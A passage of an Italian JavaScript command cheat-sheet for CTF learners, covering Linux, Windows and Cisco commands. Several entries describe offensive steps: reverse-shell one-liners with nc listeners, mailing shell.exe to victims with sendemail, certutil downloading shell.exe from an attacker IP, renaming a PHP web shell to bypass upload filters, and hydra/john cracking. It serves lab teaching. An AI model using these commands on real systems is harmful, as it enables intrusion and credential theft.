  {g:'Rete', c:'revshells.com', d:'Sito (revshells.com), il «Reverse Shell Generator»: metti IP e porta del tuo listener, scegli il tipo di shell (Bash, sh, nc/netcat, Python, PHP, PowerShell, Perl, Ruby...) e ti dà il one-liner pronto da incollare sul bersaglio. Ha anche il comando del listener già scritto (nc -lvnp porta), una sezione per stabilizzare la shell (upgrade a TTY/pty) ed encoder (URL, base64) utili quando il payload deve passare dentro un campo web. Ti evita di ricordare a memoria la sintassi di ogni linguaggio. Ricorda: come IP metti quello della TUA macchina attaccante (ip a, interfaccia tun0 su TryHackMe/HTB), non quello del bersaglio. Versione originale open-source: weibell.github.io/reverse-shell-generator (utile come mirror se revshells.com è giù, e puoi anche self-hostarla offline nel tuo lab). Solo su bersagli autorizzati.', ex:'# revshells.com (o weibell.github.io/reverse-shell-generator): IP(tun0)+porta, "Bash -i"; in ascolto: nc -lvnp 4444'},
  {g:'Rete', c:'rlwrap', d:"Avvolge un comando e gli aggiunge il supporto readline: con rlwrap nc -lvnp 443 la shell che prendi ha le frecce su/giù (cronologia), le frecce sinistra/destra e il backspace che funzionano davvero. Serve soprattutto con le shell WINDOWS (cmd.exe): lì il trucco Linux di stabilizzazione (python pty.spawn) non funziona, e rlwrap è spesso il meglio che puoi avere. La porta sotto 1024 vuole comunque sudo: sudo rlwrap nc -lvnp 443.", ex:'sudo rlwrap nc -lvnp 443'},
  {g:'Rete', c:'sendemail', d:"Invia una email dalla riga di comando, allegati compresi: in un attacco client-side/phishing lo usi per mandare un file (es. shell.exe) alle caselle del bersaglio, autenticandoti con credenziali valide. Opzioni: -f mittente, -t destinatario, -u oggetto, -m messaggio, -a allegato, -s server:porta, -xu/-xp utente e password per l\'auth. In un loop (for email in $(cat lista); do sendemail ...; done) lo spari a tutti. Prima apri il listener! Se protesta per il TLS sulla porta 25: aggiungi -o tls=no. Solo su bersagli autorizzati.", ex:'sendemail -f me@x.co -t vittima@x.co -u Fattura -m "vedi allegato" -a shell.exe -s IP:25 -xu me@x.co -xp PASS'},
  {g:'Rete', c:'python3 -m http.server', d:"Trasforma la cartella attuale in un mini server web in un secondo: perfetto per PASSARE FILE al bersaglio. Lo lanci sul tuo Kali e dal bersaglio scarichi (wget/curl su Linux, certutil su Windows). Porta di default 8000; metti 80 per sembrare traffico normale (sudo se sotto 1024). È il modo standard per consegnare exploit, shell, strumenti come pspy o linpeas. Fermi con Ctrl+C.", ex:'python3 -m http.server 80'},
  {g:'Rete', c:'exiftool', d:'Legge (e può anche modificare) i METADATI di un file: foto, PDF, documenti Office, audio. Nelle immagini mostra modello della fotocamera, data, a volte le coordinate GPS, l’autore e i campi «Comment»/«Artist»/«Description» — ed è proprio lì che in un CTF capita di trovare password, nomi utente o il flag nascosto. È il primo comando da lanciare su un file «sospetto» trovato nella macchina o scaricato da un sito. exiftool file stampa tutto. Compagni per lo stesso scopo: strings (testo leggibile dentro un file), file (che tipo è davvero, oltre l’estensione), binwalk (roba nascosta dentro un altro file).', ex:'exiftool immagine.jpg'},
  {g:'Rete', c:'file', d:'Dice che tipo è DAVVERO un file guardando i suoi primi byte (i «magic bytes»), non l\'estensione — che può mentire. Un foto.jpg che in realtà è uno zip, un eseguibile o uno script lo smaschera subito. È il primo controllo su qualsiasi file trovato o scaricato, prima di aprirlo o di darlo a un altro strumento.', ex:'file sospetto.jpg'},
  {g:'Rete', c:'strings', d:'Estrae tutto il testo leggibile (sequenze di caratteri stampabili) nascosto dentro un file binario: eseguibili, immagini, dump di memoria. In un CTF è il modo veloce per trovare password, URL, nomi di file, chiavi o il flag lasciati «in chiaro» nel file. Quasi sempre in coppia con grep per filtrare. strings -n 8 mostra solo stringhe lunghe almeno 8 caratteri (meno rumore).', ex:'strings file.bin | grep -i flag'},
  {g:'Rete', c:'binwalk', d:'Cerca file NASCOSTI DENTRO un altro file (polyglot / steganografia semplice): un\'immagine che in coda contiene uno zip, un firmware che impacchetta un intero filesystem. binwalk file elenca cosa trova; binwalk -e file li ESTRAE in una cartella _file.extracted. Il classico CTF: una foto che «pesa troppo» nasconde un archivio. Spesso dopo file/exiftool quando qualcosa non torna.', ex:'binwalk -e immagine.png'},
  {g:'Rete', c:'strings | grep -iE', d:'strings da solo tira fuori tantissima «spazzatura»: con grep -iE tieni solo le righe con le parole che ti interessano (-i ignora maiuscole, -E permette l’OR con |). Attenzione: trova solo quello che cerchi. Nel CTF del video-Yeti il testo nascosto non conteneva né key né flag, e infatti questo filtro non l’ha visto: guarda sempre anche la FINE del file (tail -c, xxd).', ex:'strings -n 6 video.mp4 | grep -iE "key|flag|pass|http"'},
  {g:'Rete', c:'ffprobe', d:'Radiografia di un file audio/video: durata, formato e soprattutto gli STREAM che contiene (video, audio, sottotitoli, allegati, dati). Uno stream in più, tipo Subtitle, Data o Attachment, è un classico nascondiglio nei CTF. -show_entries stream=width,height,coded_width,coded_height confronta le dimensioni mostrate con quelle reali: se le codificate sono molto più grandi, c’è un pezzo di immagine tagliato fuori. Fa parte di ffmpeg.', ex:'ffprobe -hide_banner video.mp4'},
  {g:'Rete', c:'ffmpeg (fotogrammi)', d:'Il coltellino svizzero per audio e video. Per l’analisi: estrae tutti i fotogrammi come immagini, così trovi un fotogramma «diverso» che passa troppo veloce per vederlo. Con -ignore_editlist 1 ignora la «lista di montaggio» dell’MP4 e tira fuori anche i fotogrammi che il lettore salterebbe. Con -vn -acodec copy estrae solo l’audio (poi spettrogramma in Audacity).', ex:'mkdir frame && ffmpeg -i video.mp4 frame/f_%04d.png'},
  {g:'Rete', c:'xxd', d:'Mostra un file in ESADECIMALE: a sinistra la posizione, al centro i byte, a destra la versione leggibile. Serve per vedere i magic bytes all’inizio (xxd file | head) e cosa c’è in coda (xxd file | tail). Al contrario, xxd -r -p trasforma una stringa esadecimale in byte veri: così ricostruisci un pezzo di file da un codice hex.', ex:'echo 7f454c46 | xxd -r -p > testa.bin'},
  {g:'Rete', c:'hexedit', d:"Editor esadecimale INTERATTIVO: come xxd, ma qui puoi anche MODIFICARE i byte. Serve soprattutto a riparare un header rovinato (magic bytes cambiati di proposito in una sfida). Comandi: frecce per muoverti, TAB passa tra la zona hex e la ASCII, digiti per sovrascrivere il byte, Ctrl+X salva ed esce, Ctrl+C esce senza salvare, Ctrl+U annulla. Esempio classico: un file che è un PNG ma con i primi byte storti; riscrivi 89 50 4E 47 0D 0A 1A 0A, salvi, e l'immagine si apre. Prima di editare controlla sempre con file e xxd cos'è davvero.", ex:'hexedit grid_dump   # TAB per hex/ASCII, Ctrl+X per salvare'},
  {g:'Rete', c:'tail -c', d:'Come tail, ma conta i BYTE invece delle righe: tail -c 3000 mostra gli ultimi 3000 byte di un file. È il modo più rapido per vedere se a un file (immagine, video, zip) è stato attaccato qualcosa IN CODA, il nascondiglio più comune: i lettori leggono solo la parte che capiscono e ignorano il resto.', ex:'tail -c 3000 video.mp4 | cat -v | less'},
  {g:'Rete', c:'dd conv=notrunc', d:'dd copia byte esatti. Con conv=notrunc SOVRASCRIVE solo una parte di un file senza tagliare il resto: per esempio i primi 64 byte, cioè l’intestazione. Nel CTF del video-Yeti così il video diventava un programma ELF. bs=1 lavora byte per byte, count quanti byte, seek da dove partire. Lavora SEMPRE su una copia: dd non chiede conferme.', ex:'cp video.mp4 yeti && dd if=testa.bin of=yeti bs=1 count=64 conv=notrunc'},
  {g:'Rete', c:'cat -v', d:'Mostra anche i caratteri INVISIBILI: quelli di controllo appaiono come ^[ o M-. Serve quando lo schermo «mente»: un programma può scrivere un testo e subito coprirlo con le sequenze di escape ANSI (^[[ … ) che spostano il cursore o cancellano la riga. Salvando l’output in un file e leggendolo con cat -v vedi tutto, anche il testo coperto.', ex:'cat -v out.txt | grep -i their'},
  {g:'Rete', c:'timeout', d:'Lancia un comando e lo ferma da solo dopo un certo tempo. Utile per catturare l’output di un programma che altrimenti resterebbe acceso (un gioco, un listener) o per non restare bloccati. Con > salvi quello che ha stampato in quei secondi.', ex:'timeout 2 ./yeti > out.txt'},
  {g:'Rete', c:'chmod +x  e  ./programma', d:'chmod +x rende un file ESEGUIBILE; poi lo lanci con ./nome (il ./ dice «quello nella cartella dove sono»). Prima controlla con file che tipo è davvero. Un file scaricato o estratto da un CTF eseguilo solo nella macchina di palestra (AttackBox), mai sul tuo computer: è codice sconosciuto.', ex:'chmod +x yeti && ./yeti'},
  {g:'Rete', c:'bypass estensione upload', d:'Quando la pagina di upload rifiuta il .php («non permesso»), spesso filtra solo quella parola. Rinomina la shell con un’estensione che il server esegue lo stesso come PHP ma che il filtro non controlla: .phtml, .php5, .php4, .php3. Provale in quest’ordine finché una passa. Altri trucchi: doppia estensione (shell.php.jpg), maiuscole (.pHP), o cambiare il Content-Type con Burp. Solo su bersagli autorizzati.', ex:'mv shell.php shell.phtml'},
  {g:'Rete', c:'hydra', d:'Prova tante password (o utenti) in automatico contro un servizio di login: SSH, FTP, form web, ecc. -l utente singolo, -L lista utenti, -P lista password. Lascialo al default (16 tentativi): -t 4 lo rallenta. Un utente con chiave SSH invece di password non esce MAI qui. Lento e rumoroso: solo su bersagli autorizzati.', ex:'hydra -l jan -P /usr/share/wordlists/rockyou.txt ssh://IP'},
  {g:'Rete', c:'smbclient', d:'Il client per le condivisioni SMB/Samba (porta 445): cartelle e file condivisi in rete, stile Windows. -L //IP/ elenca le condivisioni, -N prova l\'accesso anonimo (senza password). Entri in una condivisione con //IP/Nome -N e dentro ti muovi come in un FTP: ls, cd, get file. Spesso una share «Anonymous» aperta nasconde note con nomi utente. Solo su bersagli autorizzati.', ex:'smbclient -L //10.10.10.5/ -N'},
  {g:'Rete', c:'enum4linux', d:'Enumerazione automatica di un sistema con SMB/Samba: in un colpo prova a elencare condivisioni, utenti, gruppi e policy delle password. -a fa tutti i controlli. Il modo rapido per spremere la porta 445 senza comandi a mano. Solo su bersagli autorizzati.', ex:'enum4linux -a 10.10.10.5'},
  {g:'Rete', c:'echoscu', d:'Il «ping» del mondo DICOM (i sistemi di imaging medico: PACS, radiologia). Fa parte del toolkit DCMTK. Invia una richiesta C-ECHO a un nodo DICOM per verificare che sia vivo e accetti connessioni, prima di interrogarlo sul serio. Gli dai IP e porta (di solito 104 o 11112) e spesso le AE Title, cioè i «nomi» che DICOM usa per identificare chi chiama (-aec = chiamato, -aet = chiamante). Se risponde, il servizio DICOM è aperto: da lì si passa a findscu (cercare studi/pazienti) e movescu (scaricare le immagini). Solo su bersagli autorizzati.', ex:'echoscu -v 10.10.10.5 104'},
  {g:'Rete', c:'ssh2john', d:'Trasforma una chiave privata SSH protetta (id_rsa con passphrase) in un «hash» che John riesce a provare. La chiave da sola John non la mastica: ssh2john fa da ponte. A cosa serve: in un CTF trovi spesso un id_rsa ma all’accesso ti chiede una passphrase — la cracchi così. Flusso: ssh2john id_rsa > hash.txt, poi john --wordlist=rockyou.txt hash.txt, poi john --show. Trovata la passphrase, usi la chiave per entrare: chmod 600 id_rsa ; ssh -i id_rsa utente@IP (ti chiede la passphrase craccata). Se il comando ssh2john non c’è, è uno script Python: python3 /usr/share/john/ssh2john.py id_rsa > hash.txt. Fa parte della famiglia *2john della jumbo.', ex:'ssh2john id_rsa > hash.txt ; john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt'},
  {g:'Rete', c:'zip2john', d:'Estrae da un archivio ZIP protetto da password l\'hash che John sa craccare: legge l\'header cifrato dello zip e ne ricava una stringa tipo segreto.zip:$zip2$...$. Non apre lo zip e non prova password da solo, fa solo il «ponte»: il cracking vero lo fa poi john con la wordlist. Fa parte della famiglia *2john della versione jumbo e gestisce sia il vecchio ZipCrypto sia l\'AES degli ZIP moderni. Cugini per altri file: rar2john, 7z2john, pdf2john, office2john.', ex:'zip2john segreto.zip > hash.txt ; john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt ; john --show hash.txt'},
  {g:'Rete', c:'unzip', d:"Estrae il contenuto di un archivio ZIP. unzip file.zip scompatta nella cartella attuale; unzip -l file.zip ELENCA cosa c'è dentro senza estrarre (utile per sbirciare prima); unzip -d cartella/ file.zip estrae altrove. Se lo zip è protetto da password te la chiede: se non ce l'hai, la cracchi con zip2john + john. Trucco: se un file SENZA estensione .zip è in realtà uno ZIP (te lo dice file), unzip lo apre lo stesso o lo rinomini. L'errore «cannot find zipfile directory» significa che NON è davvero uno zip: torna a file per capire cos'è.", ex:'unzip -l grid_dump   # elenca; poi: unzip grid_dump'},
  {g:'Rete', c:'john', d:'John the Ripper: ricava una password (o passphrase) a partire dal suo hash, provando una wordlist. Lavora in locale, quindi è velocissimo (niente rete come hydra). Serve per craccare la passphrase di una chiave SSH, hash di /etc/shadow, zip protetti. --show rimostra ciò che ha già trovato.', ex:'john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt'},
  {g:'Rete', c:'john jumbo (*2john)', d:'La versione «jumbo» di John the Ripper (quella di Kali, mantenuta dalla community): aggiunge centinaia di formati e soprattutto la famiglia di convertitori *2john. Ognuno estrae un hash craccabile da un file protetto: zip2john (archivi zip), rar2john (rar), pdf2john (PDF), office2john (Word/Excel protetti), keepass2john (database KeePass), ssh2john (chiavi SSH). Il flusso è sempre lo stesso: *2john file > hash.txt, poi john con la wordlist, poi --show per rileggere il risultato. Il John «core» di base conosce pochi formati, il jumbo quasi tutto: in un CTF quando trovi un file protetto da password è il primo strumento da provare.', ex:'zip2john segreto.zip > hash.txt ; john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt ; john --show hash.txt'},
  {g:'Rete', c:'crackstation', d:'Sito (crackstation.net) che "cracca" un hash cercandolo in enormi tabelle già pronte: incolli l\'hash e, se è di una password comune e SENZA sale, ti ridà subito il testo in chiaro. Gratis e istantaneo, ma solo per hash NON salati (MD5, SHA1, NTLM...). Se c\'è il sale non funziona: lì servono john o hashcat in locale.', ex:'# incolla l\'hash su crackstation.net'},
  {g:'Rete', c:'hash-identifier', d:'Dice CHE TIPO di hash hai davanti (MD5, SHA1, bcrypt...) guardando lunghezza e formato. È il passo prima di craccarlo: ti serve per scegliere -m in hashcat o il formato in john. Alternative: hashid da terminale, o il sito hashes.com.', ex:'hash-identifier'},
  {g:'Rete', c:'hashid (hash-id.py)', d:'Identifica il tipo di hash come hash-identifier, ma più moderno e completo (oltre 200 formati). La marcia in più: con -m ti stampa direttamente il numero della modalità -m di Hashcat e con -j il formato di John, così dall\'«che hash è?» passi subito al comando di cracking senza cercare la tabella. Accetta un hash singolo oppure un file di hash. Il nome originale dello script è hash-id.py; su Kali si lancia come hashid.', ex:'hashid -m 5f4dcc3b5aa765d61d8327deb882cf99'},
  {g:'Rete', c:'hashes.com', d:'Sito (hashes.com) come CrackStation ma con qualcosa in più: in /tools identifica il tipo di hash, e prova a craccarne a lotti per lookup. Ha anche una sezione "Escrow" dove si paga per far craccare hash difficili da altri. Veloce sui classici non salati; sul ben salato serve comunque john o hashcat.', ex:'# incolla gli hash su hashes.com'},
  {g:'Rete', c:'cvedetails.com', d:"Sito (cvedetails.com) che cataloga le vulnerabilità note (CVE): cerchi un prodotto e una versione e ti mostra TUTTE le sue falle conosciute, con il punteggio di gravità (CVSS), il tipo (RCE, privilege escalation, DoS...) e se esistono exploit. È il passo DOPO nmap -sV: hai trovato servizio+versione, lo cerchi qui per sapere SE è bucabile e con cosa, poi vai su searchsploit/Exploit-DB per l'exploit vero. Alternative: NVD (nvd.nist.gov, il database ufficiale) e il sito del vendor. Solo su bersagli autorizzati.", ex:'# cvedetails.com: cerca "vsftpd 2.3.4" → lista CVE + gravità + exploit'},
  {g:'Rete', c:'hashcat', d:'Come John ma usa la scheda video (GPU): molto più veloce sui grandi volumi di hash. Devi indicargli il tipo di hash con -m (es. 0 = MD5, 1800 = sha512crypt) e la modalità con -a 0 (wordlist). Alternativa a john quando l\'hash è tanto o tosto.', ex:'hashcat -m 0 -a 0 hash.txt rockyou.txt'},
  {g:'Rete', c:'rsmangler', d:'Prende una lista di parole «base» e la GONFIA creando le varianti che un umano pigro usa davvero come password: aggiunge anni e numeri (Azienda2024, azienda123), maiuscole, leetspeak (a→4, e→3, o→0), il ! finale, la parola scritta al contrario, e unisce coppie di parole. Serve a costruire una wordlist SU MISURA per quel bersaglio, da dare poi a john/hashcat/hydra quando rockyou non basta. Coppia classica: CeWL raccoglie le parole dal sito del bersaglio, rsmangler le trasforma in migliaia di password candidate. Da poche parole mirate (OSINT) ne escono decine di migliaia: utile ma occhio a non gonfiarla troppo.', ex:'rsmangler -f parole.txt > wordlist.txt'},
  {g:'Rete', c:'cewl', d:"Custom Word List generator: visita un sito (lo «spidera», cioè segue i link) e costruisce una wordlist con le PAROLE trovate nelle pagine. Serve a farsi un dizionario SU MISURA per quel bersaglio — molto più efficace di rockyou quando le password sono legate al tema del sito (nomi di prodotti, slogan, città, persone). Opzioni utili: -d profondità del crawl, -m lunghezza minima delle parole, -w il file di output, --with-numbers tiene anche le parole con numeri, -e tira fuori pure le email. Coppia classica: cewl raccoglie le parole dal sito, rsmangler le gonfia in varianti, poi hydra/john provano il login. Solo su bersagli autorizzati.", ex:'cewl -d 2 -m 5 -w parole.txt http://target.thm'},
  {g:'Rete', c:'nikto', d:'Scanner di vulnerabilità web: cerca file pericolosi, versioni vecchie e configurazioni sbagliate su un server web. Prima occhiata rapida dopo aver trovato la porta 80/443.', ex:'nikto -h http://IP'},
  {g:'Rete', c:'ip a', d:'Mostra gli indirizzi IP delle interfacce di rete.', ex:'ip a'},
  {g:'Rete', c:'ping', d:'Controlla se un host risponde e in quanto tempo.', ex:'ping 8.8.8.8'},
  {g:'Rete', c:'ss', d:'Mostra le connessioni e le porte in ascolto (sostituisce netstat).', ex:'ss -tuln'},
  {g:'Rete', c:'curl', d:'Parla con un indirizzo web e mostra la risposta. -I solo le intestazioni, -L segue i redirect, -X POST -d invia dati, -H aggiunge un’intestazione (es. un token). Gemello di wget: curl vede, wget salva.', ex:'curl -I http://esempio.it'},
  {g:'Rete', c:'wget', d:'Scarica e salva file dal web. Con -O scegli il nome, con -c riprendi un download interrotto.', ex:'wget https://esempio.it/file.zip'},

  {g:'Aiuto', c:'man', d:'Il manuale di un comando: tutte le opzioni spiegate. Esci con q.', ex:'man ls'},
  {g:'Aiuto', c:'--help', d:'Aiuto rapido di quasi ogni comando.', ex:'gobuster --help'}
];

// Comandi Windows: Prompt dei comandi (CMD) e PowerShell.
const WINCOMMANDS = [
  {g:'Base (CMD)', c:'dir', d:'Elenca i file della cartella (come ls su Linux).', ex:'dir'},
  {g:'Base (CMD)', c:'certutil', d:"Strumento Windows per i certificati, ma gli hacker lo usano per DUE cose: (1) scaricare un file dal tuo server (vive su ogni Windows, quindi non devi installare nulla): certutil -urlcache -f http://TUO_IP/shell.exe shell.exe; (2) codificare/decodificare in base64 (certutil -encode / -decode) per far passare file o payload. È un classico LOLBin (living-off-the-land: uno strumento legittimo del sistema usato per scopi offensivi). Solo su bersagli autorizzati.", ex:'certutil -urlcache -f http://10.11.72.22/shell.exe shell.exe'},
  {g:'Base (CMD)', c:'cd', d:'Cambia cartella. cd .. torna indietro. cd da solo mostra dove sei.', ex:'cd C:\\Users'},
  {g:'Base (CMD)', c:'cls', d:'Pulisce lo schermo (come clear su Linux).', ex:'cls'},
  {g:'Base (CMD)', c:'type', d:'Mostra il contenuto di un file di testo (come cat).', ex:'type note.txt'},
  {g:'Base (CMD)', c:'more', d:'Mostra un file una schermata alla volta (Spazio avanti, q esci). Stesso comando di Linux.', ex:'more log.txt'},
  {g:'Base (CMD)', c:'copy', d:'Copia un file. Per le cartelle si usa xcopy o robocopy.', ex:'copy a.txt D:\\backup\\'},
  {g:'Base (CMD)', c:'del', d:'Cancella un file. Per una cartella: rmdir /s.', ex:'del vecchio.txt'},
  {g:'Base (CMD)', c:'mkdir', d:'Crea una cartella (anche md).', ex:'mkdir progetti'},

  {g:'Rete (Windows)', c:'ipconfig', d:'Mostra gli indirizzi IP (come ip a). ipconfig /all dà tutti i dettagli, DNS compresi.', ex:'ipconfig /all'},
  {g:'Rete (Windows)', c:'ping', d:'Controlla se un host risponde. Su Windows fa 4 tentativi e si ferma.', ex:'ping 8.8.8.8'},
  {g:'Rete (Windows)', c:'tracert', d:'Mostra le tappe fino a una destinazione (come traceroute).', ex:'tracert esempio.it'},
  {g:'Rete (Windows)', c:'nslookup', d:'Interroga il DNS: dal nome trova l’IP e viceversa.', ex:'nslookup esempio.it'},
  {g:'Rete (Windows)', c:'netstat', d:'Mostra connessioni e porte in ascolto. -ano aggiunge il PID.', ex:'netstat -ano'},
  {g:'Rete (Windows)', c:'telnet', d:'Collegamento remoto in chiaro (porta 23), insicuro. Su Windows il client va attivato dalle funzionalità. Utile per vedere se una porta è aperta.', ex:'telnet esempio.it 80'},
  {g:'Rete (Windows)', c:'ftp', d:'Trasferisce file da/verso un server (porta 21), ma in chiaro. Dentro: ls, get, put, bye. Meglio SFTP/FTPS.', ex:'ftp 10.10.10.5'},

  {g:'Sistema e processi (Windows)', c:'tasklist', d:'Elenca i processi in corso (come ps aux).', ex:'tasklist'},
  {g:'Sistema e processi (Windows)', c:'taskkill', d:'Chiude un processo dato il PID. /F lo forza (come kill -9).', ex:'taskkill /PID 4821 /F'},
  {g:'Sistema e processi (Windows)', c:'systeminfo', d:'Informazioni sul sistema: versione di Windows, patch installate, hardware.', ex:'systeminfo'},
  {g:'Sistema e processi (Windows)', c:'driverquery', d:'Elenca i driver installati (codice che gira nel kernel). /v per i dettagli. Si guardano le date: un driver vecchio o sconosciuto può essere una via di privilege escalation o un rootkit. Come lsmod/lspci su Linux.', ex:'driverquery /v'},
  {g:'Sistema e processi (Windows)', c:'whoami', d:'Dice con quale utente sei. whoami /priv mostra i privilegi.', ex:'whoami /priv'},
  {g:'Sistema e processi (Windows)', c:'sfc /scannow', d:'Controlla e ripara i file di sistema di Windows danneggiati. Parente: DISM per riparare l’immagine di sistema.', ex:'sfc /scannow'},
  {g:'Sistema e processi (Windows)', c:'chkdsk', d:'Controlla e ripara gli errori del disco (come fsck su Linux). /f ripara il file system, /r cerca anche i settori danneggiati. Da amministratore; su C: parte al riavvio.', ex:'chkdsk C: /f'},

  {g:'Utenti e gruppi (Windows)', c:'net user', d:'Elenca gli utenti locali; con un nome ne mostra i dettagli. Da admin reimposta la password: net user Nome NuovaPassword (non la recupera, la sostituisce).', ex:'net user anna NuovaPass1!'},
  {g:'Utenti e gruppi (Windows)', c:'cmdkey /list', d:'Mostra le credenziali di rete salvate (cartelle condivise, RDP). Vedi QUALI esistono, non il testo della password. /delete ne rimuove una.', ex:'cmdkey /list'},
  {g:'Utenti e gruppi (Windows)', c:'net user /active', d:'Attiva o disattiva un account. L’Administrator incorporato è spento di serie per sicurezza: sul tuo PC conviene lasciarlo così. Nei log, un Administrator riattivato è un campanello d’allarme.', ex:'net user Administrator /active:yes'},
  {g:'Utenti e gruppi (Windows)', c:'runas', d:'Esegue un programma come un altro utente (chiede la sua password). Come su/sudo -u su Linux. Per cambiare sessione vera: logoff. In sicurezza è lo strumento del movimento laterale.', ex:'runas /user:Administrator cmd'},
  {g:'Utenti e gruppi (Windows)', c:'net localgroup', d:'Mostra i gruppi locali, per esempio chi è Administrator.', ex:'net localgroup administrators'},
  {g:'Utenti e gruppi (Windows)', c:'lusrmgr.msc', d:'Apre la finestra grafica Utenti e gruppi locali: crea account, reimposta password, vede chi è Administrator. Solo su Windows Pro/Enterprise.', ex:'lusrmgr.msc'},
  {g:'Utenti e gruppi (Windows)', c:'netplwiz', d:'Finestra semplice di gestione account, presente anche su Windows Home (dove manca lusrmgr.msc).', ex:'netplwiz'},

  {g:'Console di gestione (.msc)', c:'compmgmt.msc', d:'Gestione computer: la console tuttofare. Da qui arrivi a log (Visualizzatore eventi), utenti, servizi, attività pianificate e dischi.', ex:'compmgmt.msc'},
  {g:'Console di gestione (.msc)', c:'eventvwr.msc', d:'Visualizzatore eventi: i log di Windows (errori, accessi, allarmi). L’equivalente di /var/log su Linux.', ex:'eventvwr.msc'},
  {g:'Console di gestione (.msc)', c:'services.msc', d:'Elenco dei servizi, da avviare, fermare o controllare (come systemctl).', ex:'services.msc'},
  {g:'Console di gestione (.msc)', c:'taskschd.msc', d:'Utilità di pianificazione: le attività programmate (come cron). Posto classico dove cercare la persistenza.', ex:'taskschd.msc'},

  {g:'PowerShell', c:'Get-Help', d:'Il manuale di PowerShell (come man). -Examples per i soli esempi, -Full per tutto. La prima volta è ridotto: Update-Help (da admin) scarica la guida completa.', ex:'Get-Help Get-Process -Examples'},
  {g:'PowerShell', c:'Get-Command', d:'Scopre quali comandi esistono. Get-Command *process* li cerca per parola. Con Get-Help e Get-Member è il kit per esplorare PowerShell da soli.', ex:'Get-Command *process*'},
  {g:'PowerShell', c:'Get-Member', d:'Mostra le proprietà e i metodi di un oggetto: cosa puoi leggere e fare con quello che un comando restituisce.', ex:'Get-Process | Get-Member'},
  {g:'PowerShell', c:'Find-Module', d:'Cerca moduli (pacchetti di comandi in più) nella PowerShell Gallery. Poi Install-Module li installa, da admin. È l’apt di PowerShell: installare = eseguire codice di terzi, fidati della fonte.', ex:'Find-Module *AzureAD*'},
  {g:'PowerShell', c:'Get-ChildItem', d:'Elenca file e cartelle (come ls/dir). Alias: ls, dir, gci.', ex:'Get-ChildItem C:\\'},
  {g:'PowerShell', c:'Get-Content', d:'Mostra il contenuto di un file (come cat). Alias: cat, gc.', ex:'Get-Content log.txt'},
  {g:'PowerShell', c:'Get-Process', d:'Elenca i processi come oggetti (come ps/tasklist). Alias: ps. Ordina e filtra davvero: Get-Process | Sort CPU -Desc | Select -First 5. Per chiudere: Stop-Process -Name chrome (o -Id 4821 -Force).', ex:'Get-Process | Sort CPU -Descending'},
  {g:'PowerShell', c:'Get-Service', d:'Elenca i servizi e il loro stato, come oggetti (come systemctl). Filtra: Get-Service | Where Status -eq Running. Controlla (da admin): Start-Service, Stop-Service, Restart-Service. Un servizio mal configurato è via di privilege escalation.', ex:'Get-Service | Where Status -eq "Running"'},
  {g:'PowerShell', c:'Get-ComputerInfo', d:'Tutte le info sul computer in un colpo (systeminfo in versione oggetti): versione e build di Windows, patch, dominio, BIOS, Secure Boot. Primo passo dell’enumerazione: capire se il sistema è aggiornato.', ex:'Get-ComputerInfo | Select WindowsVersion, OsBuildNumber'},
  {g:'PowerShell', c:'Get-LocalUser', d:'Elenca gli utenti locali e se sono attivi (net user in versione oggetti). Come leggere /etc/passwd. Enumerazione di base.', ex:'Get-LocalUser'},
  {g:'PowerShell', c:'Get-LocalGroupMember', d:'Mostra chi appartiene a un gruppo locale. Su Administrators vedi chi ha pieni poteri: un nome inatteso è segno di compromissione.', ex:'Get-LocalGroupMember Administrators'},
  {g:'PowerShell', c:'Select-String', d:'Cerca un testo dentro i file (come grep).', ex:'Select-String "password" .\\*.txt'},
  {g:'PowerShell', c:'Get-FileHash', d:'Calcola l’hash (impronta) di un file, come sha256sum su Linux. Serve a verificare un download (confronta con l’hash pubblicato) o a identificare un malware. Predefinito SHA-256; MD5/SHA1 sono deboli.', ex:'Get-FileHash file.zip'},
  {g:'PowerShell', c:'Get-NetIPConfiguration', d:'Configurazione di rete a oggetti (ipconfig migliorato): IP, gateway, DNS per ogni scheda. Fratelli: Get-NetIPAddress, Get-DnsClientServerAddress, Get-NetRoute. Enumerazione: dove sta la macchina nella rete.', ex:'Get-NetIPConfiguration'},
  {g:'PowerShell', c:'Get-NetTCPConnection', d:'Connessioni attive e porte in ascolto (netstat a oggetti, come ss su Linux). -State Listen per le porte aperte; con OwningProcess colleghi la porta al processo. Vie d’ingresso e connessioni sospette.', ex:'Get-NetTCPConnection -State Listen'},
  {g:'PowerShell', c:'Invoke-Command', d:'Esegue comandi su uno o più computer remoti via WinRM (come SSH per Windows). Enter-PSSession apre una sessione interattiva. In sicurezza è uno strumento classico del movimento laterale.', ex:'Invoke-Command -ComputerName PC01 -ScriptBlock { Get-Process }'}
];
const CISCOCOMMANDS = [
  {g:'Base', c:'enable', d:'Entra in modalità privilegiata (dal prompt > al prompt #). È il primo comando quando apri la CLI di un router o switch Cisco: senza, puoi solo guardare, non configurare. Si abbrevia en.', ex:'enable'},
  {g:'Base', c:'configure terminal', d:'Entra in modalità di configurazione (prompt (config)#). Da qui cambi la configurazione del dispositivo. Si abbrevia conf t. Esci con exit o end.', ex:'configure terminal'},
  {g:'Base', c:'hostname', d:'Dà un nome al dispositivo (compare nel prompt). Comodo per non confondere i router in un laboratorio con più apparati.', ex:'hostname R1'},
  {g:'Base', c:'exit / end', d:'exit torna indietro di un livello, end torna dritto al prompt #. In Packet Tracer li usi di continuo per uscire da una interfaccia o sottointerfaccia.', ex:'end'},
  {g:'Base', c:'show running-config', d:'Mostra la configurazione attiva in questo momento (quella in RAM). Il comando per controllare cosa hai davvero scritto. Si abbrevia show run.', ex:'show running-config'},
  {g:'Base', c:'copy running-config startup-config', d:'Salva la configurazione attiva così sopravvive al riavvio (dalla RAM alla memoria di avvio). Senza questo, spegnendo perdi tutto. Si abbrevia wr o copy run start.', ex:'copy running-config startup-config'},
  {g:'Base', c:'wr', d:'Abbreviazione di write memory: salva la configurazione come copy running-config startup-config, ma più in fretta e senza chiederti il nome del file. Da fare appena hai verificato che tutto funziona, su ogni router e switch. Nei corsi e negli esami Cisco si usa la versione lunga, nella pratica va benissimo wr.', ex:'wr'},
  {g:'Base', c:'do', d:'Mette davanti a un comando da modalità # (show, ping, wr...) per lanciarlo senza uscire dalla configurazione. Senza do, dentro (config)# uno show dà errore.', ex:'do show ip interface brief'},
